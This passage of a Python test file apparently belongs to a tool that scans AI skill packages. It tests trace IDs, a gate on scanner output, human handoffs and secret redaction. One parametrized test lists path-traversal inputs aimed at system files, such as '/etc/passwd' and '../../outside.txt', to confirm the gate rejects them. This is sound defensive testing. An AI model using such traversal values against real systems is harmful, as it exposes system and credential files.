    events = _run(store, tmp_path, src, skill=FakeSkillSpector(STATUS_OK))
    fetched = _data(events, "source.fetched")[0]
    assert len(fetched["skills"]) == 100
    assert fetched["skills_total"] == 130
    assert events[-1].data["status"] == "done"


class _ScriptedModel:
    """A model that answers from a list. Used only where a test needs a whole agent run, with no claude CLI."""

    model = "claude-test"

    def __init__(self, *replies):
        self.replies = list(replies)

    def provenance(self):
        return {"model_requested": "claude-test"}

    def ask(self, prompt, system, timeout):
        text = self.replies.pop(0)
        return ModelReply(text=text, stop_reason="end_turn", input_tokens=5, output_tokens=5, cost_usd=0.0,
                          seconds=0.01, models_used=["claude-test"])


def test_one_run_has_one_trace_id_in_events_investigator_and_guide_traces(store, tmp_path):
    """A run with a warning: the investigator and the guide both run, and everything carries the run's trace_id."""
    import json

    from core.guide.run import write_guide
    from core.workflow.check import run_investigation

    src = _skill(tmp_path / "src")  # line 3 of SKILL.md is "Tóm tắt văn bản."
    investigation = json.dumps({"action": "report", "findings": [], "summary": "không thấy thêm"})
    draft = json.dumps({"action": "report", "summary": "Skill tóm tắt văn bản.", "unknown": [],
                        "points": [{"section": "what", "text": "Skill tóm tắt văn bản.",
                                    "citations": [{"file": "SKILL.md", "line": 3, "quote": "Tóm tắt văn bản."}]}]})
    review = json.dumps({"action": "report", "summary": "ok",
                         "verdicts": [{"index": 1, "supported": True, "reason": "đúng dòng"}]})
    ref = _new_run(store)
    run_check(
        store, ref, runs_dir=tmp_path / "runs", fetch=_fetch_from(src),
        scanners=[InstallCheckScanner(), ScannerWithFinding(_env_finding())],
        investigator=lambda warning, source, trace, observer: run_investigation(
            warning, source, trace, observer, _ScriptedModel(investigation)),
        guide=lambda inp, guide_dir, observer: write_guide(
            inp, guide_dir, _ScriptedModel(draft, review), hooks=observer, sleep=lambda s: None),
    )
    events = store.run_events("run_w")
    assert _data(events, "verdict.decided")  # the run finished its verdict
    assert {e.trace_id for e in events} == {TRACE}
    assert any(e.actor == "agent:investigator:1" for e in events)

    run_dir = tmp_path / "runs" / "run_w"
    agent_rows = [json.loads(line) for line in (run_dir / "agent" / "worker-1-trace.jsonl").read_text(encoding="utf-8").splitlines()]
    guide_rows = [json.loads(line) for line in (run_dir / "guide" / "trace.jsonl").read_text(encoding="utf-8").splitlines()]
    assert [r["agent"]["name"] for r in guide_rows] == ["guide-writer", "reviewer"]
    assert {r["provenance"]["trace_id"] for r in agent_rows} == {TRACE}
    assert {r["provenance"]["trace_id"] for r in guide_rows} == {TRACE}


# --- W01: gate after the scan, handoff when the investigation does not finish ----------------

class BadScanOutput:
    """Deliberately wrong scan output for the gate tests: a status the workflow does not know, or a finding
    whose file names a path outside the checkout."""
    name = "skillspector"

    def __init__(self, file=None, status=STATUS_OK):
        self.file = file
        self.status = status

    def run(self, target, timeout, cancelled=None):
        findings = []
        if self.file is not None:
            findings.append(Finding(scanner="skillspector", rule_id="W01", severity="HIGH", kind=KIND_OTHER,
                                    message="đường dẫn giả", file=self.file, line=1))
        return ScanResult(scanner="skillspector", status=self.status, version="9.9.9", findings=findings,
                          coverage=Coverage(scanned=["SKILL.md"], complete=True))


@pytest.mark.parametrize("file", ["../../outside.txt", "/etc/passwd", "C:/Windows/win.ini", "a/../../b.sh", "", "a\\..\\..\\b"])
def test_gate_refuses_a_finding_path_outside_the_checkout(store, tmp_path, file):
    from core.workflow.check import scan_problems
    assert scan_problems([ScanResult(scanner="s", status=STATUS_OK, findings=[
        Finding(scanner="s", rule_id="W", severity="LOW", kind=KIND_OTHER, message="m", file=file)])]) != []


@pytest.mark.parametrize("file", ["SKILL.md", "scripts/setup.sh", "./a/b.md"])
def test_gate_accepts_paths_inside_the_checkout(file):
    from core.workflow.check import scan_problems
    assert scan_problems([ScanResult(scanner="s", status=STATUS_OK, findings=[
        Finding(scanner="s", rule_id="W", severity="LOW", kind=KIND_OTHER, message="m", file=file)])]) == []


def test_gate_stops_the_run_at_the_scan_step_and_no_later_step_runs(store, tmp_path):
    src = _skill(tmp_path / "src")
    called = []
    events = _run(store, tmp_path, src, skill=BadScanOutput(file="../../outside.txt"),
                  investigator=lambda *a: called.append(a))
    assert called == []  # the investigation never sees the bad output
    assert _data(events, "finding.added") == []
    assert _data(events, "verdict.decided") == []
    scan_steps = [s["status"] for s in _data(events, "step.finished") if s["step"] == "scan"]
    assert scan_steps == ["failed"]
    assert events[-1].type == "run.finished"
    assert events[-1].data["status"] == "failed"
    assert events[-1].data["reason"].startswith("bước scan trả kết quả sai")


def test_gate_refuses_an_unknown_scanner_status_before_it_reaches_the_log(store, tmp_path):
    src = _skill(tmp_path / "src")
    events = _run(store, tmp_path, src, skill=BadScanOutput(status="weird"))
    assert events[-1].data == {"status": "failed", "reason": "bước scan trả kết quả sai: skillspector: trạng thái không hợp lệ"}
    assert _data(events, "scanner.finished") == []


def test_clean_scan_passes_the_gate_and_the_run_completes(store, tmp_path):
    src = _skill(tmp_path / "src")
    events = _run(store, tmp_path, src, skill=FakeSkillSpector(STATUS_OK))
    assert events[-1].data == {"status": "done", "reason": "hoàn tất"}


def test_unfinished_investigation_writes_a_handoff_to_a_person(store, tmp_path):
    src = _skill(tmp_path / "src")
    events = _run(store, tmp_path, src, skill=ScannerWithFinding(_env_finding()),
                  investigator=lambda warning, source, trace, observer: Investigation(
                      warning=warning, mode=Mode.EXECUTE, stop_reason=StopReason.MAX_TURNS, turns=20))
    handoffs = _data(events, "handoff.requested")
    assert handoffs == [{"to": "human", "reason": "agent điều tra dừng sớm (max_turns), kết luận có thể chưa đủ"}]
    assert _data(events, "verdict.decided")  # the label is still decided, and stays at least INSUFFICIENT
    assert events[-1].data == {"status": "done", "reason": "hoàn tất"}


def test_investigation_that_raises_also_hands_off_and_the_scan_result_stays(store, tmp_path):
    def boom(warning, source, trace, observer):
        raise RuntimeError("không có mạng")

    src = _skill(tmp_path / "src")
    events = _run(store, tmp_path, src, skill=ScannerWithFinding(_env_finding()), investigator=boom)
    assert _data(events, "handoff.requested") == [
        {"to": "human", "reason": "agent điều tra: lỗi RuntimeError, kết luận chỉ dựa trên máy quét"}]
    assert _data(events, "finding.added")  # the scanner's finding is still in the log


def test_completed_investigation_and_clean_scan_write_no_handoff(store, tmp_path):
    src = _skill(tmp_path / "src")
    clean = _run(store, tmp_path, src, skill=FakeSkillSpector(STATUS_OK))
    assert _data(clean, "handoff.requested") == []


def test_the_default_scanners_include_osv_and_the_fixed_line_says_what_it_does():
    assert [s.name for s in default_scanners()] == ["install_check", "skillspector", "gitleaks", "osv-scanner"]
    assert "thư viện phụ thuộc: chỉ tra phiên bản ghi trong file, không cài và không đọc mã thư viện" in NOT_SCANNED_ALWAYS


def test_a_skill_without_libraries_keeps_its_label_when_osv_is_missing(store, tmp_path):
    src = _skill(tmp_path / "src")
    ref = _new_run(store)
    run_check(store, ref, runs_dir=tmp_path / "runs", fetch=_fetch_from(src),
              scanners=[InstallCheckScanner(), OsvScanner(str(tmp_path / "no-such-program"))],
              investigator=lambda *a: None, guide=_skip_guide)
    events = store.run_events("run_w")
    assert _data(events, "verdict.decided")[0]["label"] == "Chưa thấy vấn đề trong phần đã quét"
    assert _data(events, "scanner.finished")[1]["scanner"] == "osv-scanner"


# --- a secret never reaches events, traces or agents ---------------------------------------------


def test_the_value_of_a_key_is_in_no_event_file_or_agent_input(store, tmp_path):
    from core.harness.tools import ReadOnlyTools
    from core.scanners.gitleaks import GitleaksScanner
    from tests.test_gitleaks import _binary, fake_key

    if _binary() is None:
        pytest.skip("gitleaks is not installed")
    key = fake_key()
    src = _skill(tmp_path / "src", script=f"echo start\nTOKEN={key}\n")
    seen = []

    class Echo:
        """A scanner that quotes the line in its message, as a code scanner may."""

        name = "skillspector"

        def run(self, target, timeout, cancelled=None):
            found = Finding("skillspector", "E2", "HIGH", KIND_OTHER, f"TOKEN={key}", "scripts/setup.sh", 2)
            return ScanResult(scanner=self.name, status=STATUS_OK, findings=[found],
                              coverage=Coverage(scanned=["SKILL.md"], complete=True))

    def investigator(warning, source, trace_path, observer):
        tools = observer.wrap_tools(ReadOnlyTools(source))
        seen.append(warning.message + tools.read_file("scripts/setup.sh") + tools.grep("TOKEN"))
        return None

    def guide(inp, guide_dir, observer=None):
        seen.append(ReadOnlyTools(inp.source).read_file("scripts/setup.sh"))
        return _skip_guide(inp, guide_dir)

    ref = _new_run(store)
    run_check(store, ref, runs_dir=tmp_path / "runs", fetch=_fetch_from(src),
              scanners=[InstallCheckScanner(), Echo(), GitleaksScanner(_binary())],
              investigator=investigator, guide=guide)
    events = store.run_events("run_w")
    assert any(e.data["kind"] == "exposed_secret" for e in events if e.type == "finding.added")
    assert len(seen) == 2 and all(key not in text for text in seen)
    assert key not in repr([e.data for e in events])
    written = [p for p in (tmp_path / "runs").rglob("*") if p.is_file()]
    assert all(key.encode() not in p.read_bytes() for p in written)
    assert key.encode() not in b"".join(p.read_bytes() for p in tmp_path.glob("events.sqlite3*"))
